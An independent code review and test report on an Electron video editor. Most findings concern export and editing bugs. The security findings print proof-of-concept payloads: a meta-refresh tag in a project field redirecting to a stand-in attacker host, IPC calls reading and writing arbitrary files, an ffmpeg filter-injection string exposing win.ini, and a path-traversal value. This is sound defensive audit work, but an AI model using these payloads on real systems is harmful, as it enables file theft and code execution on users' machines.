# NovaCut Studio 1.0.0 — Independent Code Review & Test Report

> **Post-fix update:** every Critical and High finding below has been fixed and re-verified against the running app.
> Per-finding ledger: `review/FIXES.md` (75 fixed, 2 partial/by design, 2 remaining). Contract suites: `npm test` → 40/40.
> Live probes: `review/artifacts/fix/`. The report that follows describes the **pre-fix baseline** (commit `eeef8be`).

**Reviewed:** `C:\Users\MY\Desktop\Development\video-editing` (no git repo; ~4,100 lines of product code + 598 KB packaged asar)
**Date:** 2026-12-08 · **Reviewers:** lead + 4 parallel workstreams (UI, CLI, export engine, security) + lead data-model workstream
**Verdict:** The architecture is clean and the shipped build is current and correctly packaged, but the product is **not releasable**. The preview and the exported file disagree in at least five user-visible ways, the core drag gesture is mathematically broken, one very common character (apostrophe) aborts every export, a 100-clip timeline permanently wedges the export UI, and opening a crafted `.ncproj` leads to arbitrary file read/write and command execution. No automated test suite, lint or CI exists to catch any of this.

---

## 1. Scope, method, environment

| Workstream | Scope | Evidence |
|---|---|---|
| Lead (integration) | `main.js`, `preload.js`, cross-module semantics, GUI-vs-export pixel comparisons, packaging, data model | `review/lead-findings.md`, `review/model.md`, harnesses in `review/artifacts/lead/`, `review/artifacts/model/` |
| UI (`ui-reviewer`) | `timeline.js`, `app.js`, `props.js`, `preview.js`, `subtitles.js`, `index.html`, `style.css` — live CDP interaction tests | `review/ui.md`, 30 findings, `review/artifacts/ui/` |
| CLI (`cli-reviewer`) | `cli/cli.mjs` vs `docs/CLI.md`/README; 255 invocations, exit-code + JSON contract matrix | `review/cli.md`, 30 findings, `review/artifacts/cli/results/` |
| Export (`export-reviewer`) | `exporter.js` filter graph + export IPC; 68 fixtures, ~110 short renders, ffprobe/volumedetect/pixel/MD5 analysis | `review/export.md`, 30 findings, `review/artifacts/export/` |
| Security (`security-reviewer`) | Electron shell, loopback HTTP server, IPC surface, CSP, project-file injection, packaging | `review/security.md`, 13 findings, `review/artifacts/security/` |
| Data model (lead) | `store.js`/`util.js` invariants, undo/redo, 300-trial random-walk fuzz, malformed-project fuzz | `review/model.md`, 12 findings, `review/artifacts/model/` |

**Method notes.** Every finding is either *verified by execution* (exact command + observed output) or explicitly labelled *static reasoning*. High-severity claims from parallel reviewers were re-verified by the lead independently (transition type, mute/visible/x-y, apostrophe, 100-clip wedge, drag compounding, `/__media/` read, IPC write, project→navigation→`window.api`, ffmpeg filter injection, atempo truncation).

**Environment (important for reproduction).**
- Windows, node v24.22.3, ffmpeg/ffprobe 6.1.1 (`ffmpeg-static`/`ffprobe-static`), Electron 45 from `node_modules`.
- The host shell exports `ELECTRON_RUN_AS_NODE=1`; it must be cleared (`Remove-Item Env:ELECTRON_RUN_AS_NODE`) or `electron.exe` runs as plain Node and `main.js:18` crashes — an environment artifact, not a product bug.
- This VM has no usable GPU, so the GUI must be launched with `--no-sandbox --disable-gpu --disable-gpu-sandbox --in-process-gpu --enable-unsafe-swiftshader` (plus `NC_DEBUG_PORT` for CDP). Without them the app aborts with `GPU process isn't usable. Goodbye.`
- Renders were kept ≤ 3 s at 640×360 (one 2 s 4K) so the matrix is reproducible in minutes.

---

## 2. Severity summary

| Severity | Count (consolidated) | Examples |
|---|---|---|
| **Critical** | 3 | project file → IPC compromise; drag-to-move broken; transition type never exported |
| **High** | 17 | mute/visibility/position ignored; apostrophe kills export; 100-clip wedge; merge corrupts footage; speed 0 hang; `/__media/` file read; filter injection; cancel destroys output |
| **Medium** | 26 | quality presets ignored for webm/mp3/wav; transition length/duration semantics; fades/amix/atempo defects; corrupt-project handling; undo gaps; UI affordances that lie |
| **Low** | 33 | thresholds, rounding, CSP gaps, debug hooks, packaging notes, cosmetic contract mismatches |
| **Total unique** | **79** | 115 raw findings across the six reports, de-duplicated |

Machine-readable consolidation: `review/findings.json` (id, severity, title, file, line, sources, verified).

---

## 3. Critical findings

### R1 — Crafted project file → arbitrary file read/write and process execution (project → RCE)
**Sources:** security F1/F2/F3, UI-21, model M6 · **Verified by execution (lead re-verified)**

`timeline.js:34-35` assigns `tooltip.innerHTML = html` using `media.name` (`:628`) and `transition.type` (`:618`), both taken verbatim from the `.ncproj`. The CSP (`script-src 'self'`) blocks inline handlers, but two escapes remain:

1. `<iframe src="/__media/<any local .html>">` — the loopback server sends **no CSP header**, so the framed document runs JS in the app origin and reaches `window.parent.api` (16 methods).
2. `<meta http-equiv="refresh" content="1;url=http://attacker/">` inserted via `innerHTML` **navigates the top window** (HTML spec "shared declarative refresh steps"); `main.js` has no `will-navigate` guard, so the preload re-runs on the attacker origin and `window.api` survives.

Lead reproduction (live GUI, crafted project whose `media[0].name` is a meta-refresh tag):
```
tooltip -> <b><meta http-equiv="refresh" content="1;url=http://127.0.0.1:8899/evil"></b>…
3.5 s later -> {"href":"http://127.0.0.1:8899/evil","api":"object","keys":16}
```
`window.api` exposes, with **no sender/origin/path validation** (`main.js:279-280, 254-259, 297-334, 344-350`):
```
readProject('C:\\Windows\\win.ini')      -> file contents      (verified)
writeProject(<any path>, <any bytes>)    -> true               (verified, file created)
thumb(src, 0, <any outPath>)             -> recursive mkdir + ffmpeg write
startExport(['-f','lavfi',…, out])       -> arbitrary ffmpeg argv (mp4 written)
saveRecording(buf, 'x/../../escaped.bin')-> writes above recordings/
```
**Impact:** opening a shared project and hovering a clip = full user-level compromise (persistence via startup folder, arbitrary file corruption, data theft). **Fix:** escape/whitelist tooltip sources (`textContent`, no HTML), add `will-navigate` + `setWindowOpenHandler` deny-all, validate `event.senderFrame.url` in every IPC handler, add path allow-lists and a `Content-Security-Policy` response header on server responses, and remove `window.api` from non-app origins (preload gate).

### R2 — Dragging a clip compounds the pointer delta on every mouse event
**Sources:** UI-01 · **Verified by execution (lead re-verified with trusted CDP input)**

`timeline.js:676-709`: `dt` is measured from the original `drag.startX`, but `orig` is re-read from the clip's **already-moved** `start` on every `pointermove` (`:685`), then `clip.start = orig + dt`. Each event re-applies the whole cumulative delta, so the final position depends on how many mousemove events the OS emits.

Lead reproduction (one 4 s clip at 0 s, zoom 1 = 50 px/s, snap off, three moves of +100 px = +2 s each):
```
expected: 2 → 4 → 6        observed: 2 → 6 → 12
final start = 12 s for a 6 s pointer travel
```
**Impact:** the primary editing gesture (move/duplicate clips, including vertical track moves) is unusable; clips overshoot wildly and results are non-deterministic. **Fix:** capture the original starts once at `pointerdown` and compute `orig + dt` from that snapshot (or use `drag.lastX` increments).

### R3 — Every transition type exports as a plain cross-dissolve
**Sources:** lead L1, export F1, cli, UI-06 · **Verified by execution (three independent paths)**

`exporter.js:161` calls `prevClipFor(labels, label)` with the **string** label, but `prevClipFor` (`:304-307`) compares `l.label === label.label` → `undefined` → `-1` → returns `null` → `type` always falls back to `'fade'` (`:162`).

Evidence:
- Requested `wipeleft`; generated graph: `[vc0][vc1]xfade=transition=fade:duration=1.000:offset=9.000`
- All 16 `TRANSITION_LIST` exports are **MD5-identical** (`73916094E855A620E1AF55696C56A7A9`); substituting only the type string in a patch test yields 16 visually distinct files, so the pipeline itself works.
- A `fadeblack` project exports a linear A→B blend: frames at 9.0/9.25/9.5/9.75 s = (123,130,125) → (114,120,118) → (107,110,113) → (97,100,106), whereas real `fadeblack` dips to black at the midpoint (verified against ffmpeg 6.1.1 standalone: 2.25 s → (0,0,0)).
- `transition --type notatransition` also exits 0.

**Impact:** the entire transition feature set advertised in the README (wipes, slides, circle, radial, pixelize, zoom, fade-to-black/white) is a no-op in the delivered file, and preview/export disagree. **Fix:** pass the entry object (or match by string), validate the type against `TRANSITION_LIST`.

---

## 4. High findings

### R4 — Mute (clip and track) is ignored by the export engine
`exporter.js:99-119` reads only `clip.volume`; `clip.muted` and `track.muted` appear 0 times in the file (preview mutes them at `preview.js:234-235`).
Evidence: mp3 export of the same 5 s music clip with `clip.muted=true` vs `false` → both `mean_volume: -24.5 dB, max_volume: -21.5 dB`; `track.muted=true` → identical. Muted audio is audible in the final file.

### R5 — Hidden video tracks are still composited
`exporter.js:44` filters only `clips.length > 0`; `track.visible` is never read.
Evidence: project whose **only** track has `visible:false` → preview at t=2 is black (mean 0,0,0, 0 % non-black), export frame at t=2 is the clip's content (mean 91.9, 91.9, 103, 100 % non-black).

### R6 — Clip position (X/Y) is ignored by the export engine
`exporter.js:72-81` applies only `transform.scale` and `transform.rotation`.
Evidence: two 1280×720 exports of the same 3 s clip, `(x,y)=(0,0)` vs `(600,300)` → **byte-identical** files (739,462 bytes), `psnr` = `inf`; preview does move the picture. The Properties "Position X/Y" controls are export no-ops (PiP/layering per README is impossible).

### R7 — An apostrophe in any title or subtitle aborts the export
`util.js:35-44` (`escapeDrawtext`) and `exporter.js:9-17` (`escapeSub`) escape `'` as `\'`, but inside the single-quoted filtergraph argument a backslash does not escape a quote — the quote closes the string and the rest of the graph is parsed as drawtext options.
Evidence (`node cli/cli.mjs frame`):
| text | result |
|---|---|
| title `it's here` | exit 3 — `Error applying option 'bordercolor' to filter 'drawtext': Invalid argument` |
| subtitle `it's here` | exit 3 — `[AVFilterGraph] No such filter: '0.000'` |
| title/subtitle `[Intro]`, `Chapter: One`, `100% sure` | exit 0 (brackets/colons/percent are safe) |
| isolated ffmpeg `text='it\'s'` | exit 0 but renders **"its"** — the apostrophe is silently dropped |
Correct form is `'\''` (or `textfile=`). **Impact:** any normal English title such as "It's a wrap" cannot be exported; this is a guaranteed first-day support ticket.

### R8 — A 100-clip timeline fails to spawn ffmpeg and permanently wedges the export UI
`main.js:300` spawns ffmpeg with one `-filter_complex` argument; Windows caps the command line at 32,767 chars.
Evidence: 40 clips → exit 0; 100 clips → `{"error":"ffmpeg failed to start: spawn ENAMETOOLONG"}`, exit 3. Because `main.js:300` has no try/catch and `runExport` (`exporter.js:320-359`) has no `try/finally`, the rejection leaves the GUI stuck — lead-verified in the live app:
```
{"caught":"Error invoking remote method 'export:start': Error: spawn ENAMETOOLONG",
 "isExporting":true,"progressModalHidden":false,"expText":"Starting encoder…","barWidth":"0%"}
```
The progress modal never closes, Cancel does nothing, and every later export attempt is blocked. **Fix:** write the filter graph to a file with `-filter_complex_script`, wrap spawn in try/catch, and reset `exporting` in `finally`.

### R9 — "Merge with Next" silently replaces footage
`store.js:422-443` checks only same media + adjacency, then extends the first clip's duration while keeping its `inPoint`/`speed`.
Evidence: A (inPoint 0, 5 s) + B (same media, inPoint 10, 5 s) → `merged=true, duration=10, inPoint=0`: the merged clip plays source 0–10 s, destroying B's 10–15 s content. Different speeds merge too (A 1×/5 s + B 0.5×/2 s → `duration=7, speed=1`). No warning.

### R10 — Speed is unvalidated: 0/negative hangs the exporter in an infinite loop; NaN corrupts the project
`store.js:269-278`; `exporter.js:19-27` `atempoChain`: `while (s < 0.5) { parts.push(0.5); s /= 0.5; }` never terminates for `s <= 0`.
Evidence: `props --speed 0` → export dies with `{"error":"Invalid array length"}` (134,217,728 pushes); `--speed -1` yields `duration:-8`; `setClipProp('A','speed',NaN)` → `speed=NaN, duration=NaN`, and `serialize()` turns the duration into JSON `null` — a silently corrupt project on reload. The UI clamps 0.1–10, but the CLI and project files do not.

### R11 — The Properties "Start" field bypasses reconciliation (un-reconciled overlaps)
`props.js:15` → `store.setClipProp(id,'start',v)`; `store.js:258-280` only reconciles for `speed`.
Evidence (live GUI): A(0–5 s), B(5–10 s); set B.start=2 → `[{A,0,5,tr:null},{B,2,5,tr:null}]` — 3 s overlap with no transition; export then hard-cuts/jumps content and `validate` reports the project as broken afterwards.

### R12 — Preview never renders the outgoing half of a transition
`preview.js:114-122`: actives are filtered with `t >= c.start`, so `role = t >= clip.start ? 'in' : 'out'` is always `'in'`; `transitionProgress()` also returns `null` for the first clip of a track (`idx <= 0`).
Evidence: `fadeblack` project, preview at t=9.5 s (mid-transition) = mean (125,129,126) — the outgoing clip at full opacity; a real fade-to-black midpoint is black. Outgoing clips also never wipe/slide out, so wipe/slide previews are wrong in both halves.

### R13 — Local HTTP server serves any file on disk without authentication
`main.js:114-152`: `/__media/<absolute path>` is streamed with Range support, loopback-only, no token, no Host/Origin validation.
Evidence: `GET http://127.0.0.1:<port>/__media/C:/Windows/win.ini` → `200`, body `; for 16-bit app support / [fonts]…`; a spoofed `Host:`/`Origin:` header still returns 200. Any local process of any user can read every file the app user can read; a web page can reach it by DNS rebinding once it guesses the random port. **Fix:** per-launch random token in the URL, `Host` check, and a media-root allow-list.

### R14 — ffmpeg filter-graph injection from project fields → local file exfiltration
`exporter.js:90, 164, 251-253` interpolate `title.size/color/x/y`, `transition.type`, `subtitleStyle.size/color/bottom` into filter strings without escaping/validation.
Evidence: `title.color = "white,drawtext=textfile='C\\:/Windows/win.ini':fontsize=44:x=40:y=300"` → `frame` exits 0 and renders win.ini's contents into the PNG; the control case with a nonexistent textfile exits 3 (`Error initializing filters`), proving the path is really opened. Also accepted: `title.size`, `transition.type`, `subtitleStyle.color` injection. Needs no renderer script — just "open crafted project, press Export".

### R15 — CLI contract does not match its documentation, and several commands lie
From 255 executions (`review/cli.md`):
- `delete` on a **locked** track: exit 0 `{"deleted":"…"}` while `status` still shows the clip (`store.js:329` skips locked tracks; CLI never re-checks).
- `transition --duration 0.1` (the documented minimum) **deletes** the transition: `clipEnd − 0.1 = 4.899… < MIN_TRANSITION` → `reconcileTrack` drops it and pushes the next clip.
- Documented JSON keys do not exist: `validate` returns `{warnings}` not `{valid,warnings}`; `import` returns `{added:[{id,name,kind,duration}],skipped}` not `{imported:[…width,height]}`; `split` returns one `newClipId`; `status` has no top-level `clips`/`subtitles`.
- Exit codes contradict the table: `--fps 0/-1`, `--width 0/-100` → exit 3 (documented: 2); missing/probe-failed `import` file → exit 0; `frame --at 100` (beyond timeline) → exit 3.
- Dev-mode `electron . --cli help` is broken: `process.resourcesPath` is truthy under `electron .`, so `main.js:25-39` resolves `cli/cli.mjs` inside the Electron dist dir → `ERR_MODULE_NOT_FOUND`, exit 2, stdout `"\r\n"`. The packaged exe's `--cli` works (verified: help/status/export exit 0).
- Concurrency/atomicity: two simultaneous imports lose one media in 5/5 trials (both report `ok:true`); killing a save of a 24.6 MB project left a **0-byte `.ncproj`** in 2/24 trials (`writeFileSync`, no temp+rename).
- `--no-save` semantics are inverted for `--no-save false` (still skips saving) and `--no-save=true` (saves).
- stderr is not "progress JSON lines only": 251/255 runs carried Node's `MODULE_TYPELESS_PACKAGE_JSON` warning.

### R16 — Export dialog's transition Type/Duration are dead controls
`props.js:35-40, 113-120`: the transition section only reacts when `state.selectedTransition` is set, but it is rendered when a **clip** is selected (its outgoing transition), so changing Type/Duration there does nothing. Combined with R3, the transition editor is inert end-to-end.

### R17 — Cancelling or failing an export destroys the destination file
`main.js:297-334` spawns ffmpeg with `-y` straight to the user-chosen path; `SIGKILL` on cancel leaves a truncated container.
Evidence: cancel 700 ms into a 1080p60 export → `{ok:false,canceled:true}`, file exists at 524,336 bytes, `ffprobe`: `moov atom not found / Invalid data found when processing input` (an earlier run left a 48-byte stub). Any previous file at that path is already gone. Same for any mid-encode failure.

### R18 — Preview and export disagree on volume, transitions and titles
- `state.masterVolume` is preview-only (`preview.js:234`; absent from `exporter.js`): master volume 0 still exports at −24.5 dB.
- Preview clamps clip volume to 100 % (`preview.js:242`), export amplifies up to 200 % (`volume=`).
- Preview honours transition types and renders multi-line titles; export always cross-fades (R3) and collapses title newlines to spaces (`util.js:43`).
- Video `fadeIn/fadeOut` fades RGB to opaque black (`exporter.js:85-86`) and hides lower tracks, while preview fades alpha.

### R19 — WebM/MP3/WAV ignore the quality preset
`exporter.js:281-286`: webm is hardcoded `-crf 32 -b:v 0`; mp3 is fixed 320 kbps; wav is fixed PCM16.
Evidence: webm low vs high = byte-identical (258,541 B both, MD5 equal); mp3 low vs high = identical (122,068 B); mp4 control scales 111,676 → 245,991 B.

### R20 — Transition duration is never read; over-long transitions silently truncate
`exporter.js:159-172, 210-220` derives length purely from geometric overlap and ignores `clip.transition.duration`.
Evidence: overlap larger than the shorter clip (A 0–1 s, B start 0.1 s dur 0.2 s) → `xfade duration=0.900` on a 0.2 s input; ffmpeg exits 0, the CLI reports `ok:true`, but the tail is black and audio is 0.80 s vs video 1.00 s. The threshold also mismatches the model (exporter 0.08 s vs `MIN_TRANSITION` 0.1 s), and exactly 0.08 s falls to `concat` because `1.0 − 0.92 = 0.0799…`.

---

## 5. Medium findings (condensed)

| # | Finding | Evidence / file |
|---|---|---|
| M-01 | Chained `atempo` truncates audio at low speeds (0.1× → 1.818 s vs 2.000 s video; 0.5× → 1.972 s) | ffprobe stream durations, `exporter.js:19-27` |
| M-02 | `amix normalize=0` with no limiter clips multi-track mixes (max 0.0 dB, `histogram_0db: 17486`) | `exporter.js:272` |
| M-03 | CJK/emoji titles render as `.notdef` tofu (pinned `arial.ttf`; `你`/`🎬`/U+E000 = 202 ink px each) | `exporter.js:6,90` |
| M-04 | Progress shows `NaN%` / `-0%` / `(-1:-1 / 0:10)`; first `out_time_ms=N/A` → NaN | `main.js:304-318`, verified in live UI |
| M-05 | `onExportProgress` calls `removeAllListeners`, so any prior consumer gets 0 events; `onMenu` accumulates duplicates | `preload.js:20-26` |
| M-06 | Corrupt project files accepted: missing `transform` → export throws `Cannot read properties of undefined (reading 'scale')` and the preview rAF loop throws every frame; `duration:"2"` accepted; duplicate ids accepted; UTF-8 BOM → raw parser error | `store.js:509-523`, crafted fixtures |
| M-07 | Clip referencing a missing `mediaId` → **all-black export with exit 0** | `exporter.js:51-52` |
| M-08 | Empty tracks can never be deleted, and the UI prints the inverted reason ("Track is not empty - clear it first"); non-empty tracks delete without confirmation | `store.js:460-467`, `timeline.js:946` |
| M-09 | `deleteSelection` returns `true` while deleting nothing on locked tracks (GUI and CLI both report success) | `store.js:323-347` |
| M-10 | Undo is a no-op for opacity and volume sliders (history pushed after mutation, always under key `volume`) | `props.js:18,23,54-67`, verified in live UI |
| M-11 | A plain click on a clip pushes a history entry and marks the project dirty; track rename is not undoable | `timeline.js:566-579, 937-940` |
| M-12 | Timeline scroll offset applied twice → header column scrolls away and zoom-at-cursor drifts | `timeline.js:81-89, 211-216, 369-431` |
| M-13 | Broken thumbnail URL → a new `Image()` + HTTP request on every redraw (41 requests in 1 s of pointer moves) | `timeline.js:229-237` |
| M-14 | "Remove from Library" silently deletes that media's clips from the timeline | `app.js:92-101` |
| M-15 | Subtitle tab does not refresh after importing subtitles (cues invisible until tab switch) | `app.js:136-146` |
| M-16 | "Match source" fps lies for <30 fps footage (30 fps floor) | `app.js:356-363` |
| M-17 | Voiceover: if `MediaRecorder` construction throws after `getUserMedia` succeeded, the mic stream is never stopped | `app.js:219-232` |
| M-18 | Additive marquee toggles already-selected clips **off**; status reports picked count, not selected count | `timeline.js:727-746` |
| M-19 | Format selector does not control the container (extension wins); audio-only formats still show Resolution/Quality | `app.js:332-364` |
| M-20 | Export dialog can be re-opened during an export (`isExporting` imported but unused) | `app.js:46,320-370` |
| M-21 | ffmpeg SSRF: `media.path` accepts remote protocols (`http://…` fetched by ffmpeg, bypassing CSP `connect-src`) | `exporter.js:57,59`, probe log |
| M-22 | `media:thumb` arbitrary `outPath` + recursive mkdir; `record:save` ext path traversal (`x/../../escaped.bin`) | `main.js:254-259, 344-350` |
| M-23 | Production debug hooks: unconditional `window.__novacut`, unauthenticated `NC_DEBUG_PORT` CDP, `startup-paths.txt`, `ffmpeg-last-error.log` | `app.js:538-547`, `main.js:53-65, 303, 328` |
| M-24 | CSP gaps: meta-only, no `object-src`/`base-uri`/`form-action`/`frame-ancestors`, no CSP header on server responses, verified `<base href>` hijack | `index.html:5` |
| M-25 | Title newlines collapsed to spaces while preview renders multiple lines | `util.js:43` |
| M-26 | `subtitleStyle.size/bottom` of `0` treated as unset via `||` | `exporter.js:251-252` |

---

## 6. Low findings (condensed)

- **Export settings:** odd width/height silently rounded (641×361 → 640×360); `--fps 0/-1`, `--width 0/-100` produce opaque lavfi input errors (exit 3, not a validation error); wrong extension (`--format mp4 --out x.avi`) succeeds as AVI with H.264/AAC and duration drift; raw ffmpeg status `4294967294` reaches the user; double-export race breaks cancel (`exportProc` nulled by the first close handler).
- **Model:** `fmtTC` breaks for 23.976/29.97/0/NaN fps (`00:00:01:15.030000000000001`, `NaN:NaN:NaN:NaN`); `reconcileTrack` iterates a stale sorted snapshot (fuzz found tie-start clips with transition duration ≠ overlap); `removeMedia` ignores track locks; history snapshots are full-project JSON strings (60 × project size).
- **UI:** zoom slider/±/select never repaint the timeline; titles render on hidden tracks and audio-track clips; media-bin duplicate detection is case-sensitive; `doSaveAs` clears `currentFile` before the dialog; subtitle cue editor accepts start > end; colour picker floods history; preview draws overlaps in array order and hardcodes audio fade role `in`; short clips are all "edge" for razor/trim and splits within 0.05 s are silently ignored; context menu offers 8 transition types vs 16 in Properties; README "Fade to White" is not implemented; drop-import status counts attempted paths; "Add to Timeline at Playhead" on an occupied playhead silently creates a transition.
- **CLI:** `move --track` silently no-ops on incompatible/locked targets; `add` ignores track lock; `--at 1e9` accepted; `import` accepts any extension (`.txt` → video); `frame --out x.mp4` writes MP4 but returns `{png}`; inverted subtitle cues silently rewritten (5→5.5); docs overclaim GUI parity; `.ncproj` media duration differs from ffprobe (15.047 vs 15.046531).
- **Security:** static-server prefix-match guard bypass via a sibling `renderer*` directory (`/../renderer_x_probe/x.txt` → 200); double `decodeURIComponent`; `sandbox:false` renderer; `--cli` appends `--no-sandbox`; renderer source ships loose beside the exe and is dynamic-imported by the main process in `--cli` mode.
- **Robustness:** GUI never calls `app.disableHardwareAcceleration()` outside `--cli`, so GPU-less hosts hard-abort at startup.

---

## 7. Documentation vs actual behaviour

| Claim (README / docs/CLI.md) | Actual |
|---|---|
| Track mute / lock / visibility controls | mute and visibility are ignored by the export engine |
| 8+ transition types; click the diamond to change type | export always cross-dissolves (R3); the Properties Type/Duration controls are inert (R16) |
| Clip position, scale, rotation for PiP | position X/Y ignored by export (R6) |
| Volume + fade in/out; master volume | fade/volume applied, but mute ignored (R4); master volume is preview-only (R18) |
| Quality presets Low/Medium/High/Custom | honored for MP4/MOV only; WebM/MP3/WAV ignore it (R19); there is no custom-bitrate UI |
| Export progress bar with cancel | shows `NaN%`/negative time; cancel leaves a corrupt file and destroys the previous one (R17, M-04) |
| Undo/redo, every edit reversible, 60 steps | sliders and track rename are not undoable (M-10/M-11); "Merge with Next" corrupts footage (R9) |
| Subtitles burned in with word-wrap | works, except any apostrophe aborts export (R7) |
| "CLI output identical to the GUI", documented JSON contract | different data keys than documented; dev-mode `--cli` broken; concurrent edits lost; 0-byte projects possible (R15) |
| Voice recording requires mic permission | works, but a `MediaRecorder` failure leaks the mic stream (M-17) |
| Frame-accurate trimming | razor split verified correct; trim-by-drag not verified (static boundary issues in UI-26) |
| "Fade to White" transition | not implemented anywhere |

---

## 8. What works well (verified)

- **Architecture:** one ES-module core (`store`/`exporter`/`subtitles`/`util`) shared by the GUI and the headless CLI; no duplicated export logic; the packaged build is current (all `dist/win-unpacked/cli/core/*.js` and `cli.mjs` hashes equal the working tree; `asarUnpack` correct; `node_modules` bundled).
- **Packaged CLI works:** `dist\win-unpacked\NovaCut Studio.exe --cli help|status|export` all exit 0 with valid JSON and a correct 2.000 s MP4.
- **Composition basics:** overlay order matches preview (track index 0 on top), opacity 0/0.5 correct, scale+rotation correct, image clips correct, gaps (`tpad`/`apad`) correct, 4K and vertical letterbox math correct, audio-only exports truly skip video encode, empty-timeline error is clean (exit 2), overwrite works.
- **Speed math:** `setpts` output duration matches `clip.duration` at 0.1/0.5/2/10×.
- **Data model:** `splitClipAt` correct for speed/inPoint combinations and boundary margins; duration/inPoint clamps correct; undo/redo snapshots lossless with an exact 60-entry cap; serialize→deserialize stable and forward-compatible; `uid()` 0 collisions in 200k calls; `addTrack` naming collision-free.
- **Security posture where present:** `contextIsolation:true`, `nodeIntegration:false`, CSP meta present, ffmpeg invoked with an argv array (no shell), no `eval` in app code.

---

## 9. Recommended fix order

**P0 — release blockers (days)**
1. R2 drag compounding (one-line snapshot fix) — core editing is unusable.
2. R3 transition type lookup + R16 wiring — the headline feature is a no-op.
3. R7 apostrophe escaping (`'\''` or `textfile=`) — normal titles fail.
4. R1 security chain: tooltip → `textContent`; `will-navigate`/`setWindowOpenHandler` deny; IPC sender/path validation; CSP response header; token on `/__media/`.
5. R8 `-filter_complex_script` + try/catch/finally; R17 write to a temp file and rename on success.
6. R4/R5/R6 honour `muted`, `visible`, `transform.x/y`; R10 validate speed > 0; R9 refuse unsafe merges.

**P1 — correctness/contract (1–2 weeks)**
7. R11 reconcile on Start edits; R13/R14 validate/escape every filter interpolation; R19 quality presets; R20 transition duration semantics; M-01/M-02 audio (atempo, limiter); M-04/M-05 progress; R15 CLI contract + atomic saves + concurrency guard; M-06 project schema validation.

**P2 — polish**
8. Remaining Medium/Low items; add a test suite (the repo has none) with the fixtures already produced under `review/artifacts/**`, plus a CI job running the CLI matrix and a headless export smoke test; add ESLint + `node --check`; add an integration test that asserts preview pixels == exported pixels for a fixed project.

---

## 10. Coverage gaps / not tested

- Real GPU rendering, NSIS install/uninstall, portable-exe launch, code-signing/SmartScreen.
- Voice recording with a real microphone; media import of every advertised container (MKV/AVI/WMV/FLV/TS/M2TS/3GP/GIF/FLAC/OGG/WMA/TIFF); very large files (>1 GB) and network paths.
- Long 4K/60 fps renders, memory ceiling, and export performance.
- Accessibility (keyboard-only operation, focus management), DPI scaling, high-contrast themes, i18n.
- Concurrent GUI + CLI editing of the same project; crash/restart recovery.
- Trim-by-drag was only reasoned about statically (synthetic pointer capture is unreliable); real mouse trim should be re-tested.

---

## 11. Artifacts & reproduction

```
review/
  REPORT.md            this report
  findings.json        consolidated machine-readable findings (id, severity, file, line, sources, verified)
  lead-findings.md     lead's executed findings L1-L11
  ui.md                renderer UI review (30 findings)
  cli.md               CLI contract review (30 findings)
  export.md            export engine review (30 findings)
  security.md          Electron security review (13 findings)
  model.md             data model review (12 findings)
  artifacts/
    lead/              gui-e2e.mjs, gui-e2e2.mjs, gui-props*.mjs, verify-*.mjs, edge-matrix.mjs, args-dump*.mjs, results JSON/PNG/MP4
    model/             model-fuzz.mjs, model-fuzz2.mjs, dump-run.mjs, model-results.json, fuzz-violation.json
    ui/                CDP harness (cdp.mjs, t*.mjs), screenshots, JSON evidence
    cli/               results/ (265 records), fixtures, logs
    export/            proj/, out/, logs/, frames/, harness scripts
    security/          PoC projects, probe logs, inject-frame.png, asar-extract/
```

Rerun a few key checks in minutes:
```powershell
node review/artifacts/lead/args-dump2.mjs                 # R3: graph shows xfade=transition=fade for wipeleft
node review/artifacts/lead/verify-export.mjs              # R8: 100 clips -> spawn ENAMETOOLONG
node review/artifacts/model/model-fuzz.mjs                # data-model invariants (17 failing checks)
node review/artifacts/lead/edge-matrix.mjs                # export edge matrix (formats, titles, subtitles)
# GUI (needs ELECTRON_RUN_AS_NODE cleared + GPU-less flags):
#   node review/artifacts/lead/gui-e2e2.mjs 9336           # preview vs export: fadeblack, hidden track, progress, cancel
#   node review/artifacts/lead/verify-drag.mjs 9338        # R2: drag +300px -> start 12s instead of 6s
```

**No project source file was modified during this review.** All new files live under `review/`. One reviewer's `@electron/asar extract-file` temporarily wrote copies into the project root; `main.js`, `preload.js` and `package.json` were restored byte-exact (15,665 / 1,380 / 1,487 bytes) and stray copies removed.
